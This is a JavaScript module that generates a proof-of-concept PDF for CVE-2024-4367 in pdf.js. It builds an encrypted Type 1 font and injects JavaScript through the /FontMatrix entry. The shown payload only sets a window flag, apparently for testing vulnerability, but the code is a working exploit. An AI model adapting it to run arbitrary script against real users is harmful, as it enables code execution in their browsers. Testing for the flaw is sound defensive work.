// A PDF that tries CVE-2024-4367: pdf.js before 4.2.67 pasted /FontMatrix into generated code, so a text item in it ran as JavaScript.
// The "attack" here only sets a flag on the page. The font is a tiny Type 1 program with one glyph, built on the fly.
import { PDFDocument, PDFName, PDFRawStream, PDFString } from 'pdf-lib';

// Type 1 encryption (eexec key 55665, charstrings 4330), with four filler bytes in front
function crypt(text, r) {
  return Buffer.from([...Buffer.from('    ' + text, 'latin1')].map(b => { const c = b ^ (r >> 8); r = ((c + r) * 52845 + 22719) & 0xffff; return c; }));
}
// numbers -107..107 take one byte, bigger ones the five-byte form
const num = n => Math.abs(n) <= 107 ? [n + 139] : [255, (n >> 24) & 255, (n >> 16) & 255, (n >> 8) & 255, n & 255];
const charstring = (...ops) => crypt(Buffer.from(ops.flat()).toString('latin1'), 4330).toString('latin1');

function type1() {
  const HSBW = 13, RMOVETO = 21, RLINETO = 5, CLOSE = 9, END = 14;
  const a = charstring(num(0), num(600), HSBW, num(50), num(0), RMOVETO, num(500), num(0), RLINETO, num(0), num(700), RLINETO, num(-500), num(0), RLINETO, CLOSE, END);
  const nd = charstring(num(0), num(600), HSBW, END);
  const head = Buffer.from('%!PS-AdobeFont-1.0: Evil\n/FontName /Evil def\n/Encoding StandardEncoding def\n/FontBBox {0 0 600 700} readonly def\ncurrentdict end\ncurrentfile eexec\n', 'latin1');
  const body = crypt(`dup /Private 8 dict dup begin\n/lenIV 4 def\n/Subrs 0 array\n2 index /CharStrings 2 dict dup begin\n/.notdef ${nd.length} RD ${nd} ND\n/A ${a.length} RD ${a} ND\nend\nend\nmark currentfile closefile\n`, 55665);
  return { data: Buffer.concat([head, body]), l1: head.length, l2: body.length };
}

export async function makeEvilPdf(flag = '__evil') {
  const doc = await PDFDocument.create(), cx = doc.context, f = type1();
  const file = cx.register(PDFRawStream.of(cx.obj({ Length: f.data.length, Length1: f.l1, Length2: f.l2, Length3: 0 }), f.data));
  const desc = cx.register(cx.obj({ Type: 'FontDescriptor', FontName: 'Evil', Flags: 4, FontBBox: [0, 0, 600, 700], ItalicAngle: 0, Ascent: 700, Descent: 0, CapHeight: 700, StemV: 80, FontFile: file }));
  const font = cx.register(cx.obj({ Type: 'Font', Subtype: 'Type1', BaseFont: 'Evil', FirstChar: 65, LastChar: 65, Widths: [600], FontDescriptor: desc,
    FontMatrix: [0.001, 0, 0, 0.001, 0, PDFString.of(`0\\); window.${flag}=1 //`)] }));
  const p = doc.addPage([595, 842]);
  p.node.set(PDFName.of('Resources'), cx.obj({ Font: { F1: font } }));
  // text mode 7 (clip) makes pdf.js draw the glyph as a path: that is the code it generated
  const body = Buffer.from('q BT 7 Tr /F1 100 Tf 60 600 Td (A) Tj ET 0 0 595 842 re f Q\n');
  p.node.set(PDFName.of('Contents'), cx.register(PDFRawStream.of(cx.obj({ Length: body.length }), body)));
  return Buffer.from(await doc.save({ useObjectStreams: false }));
}
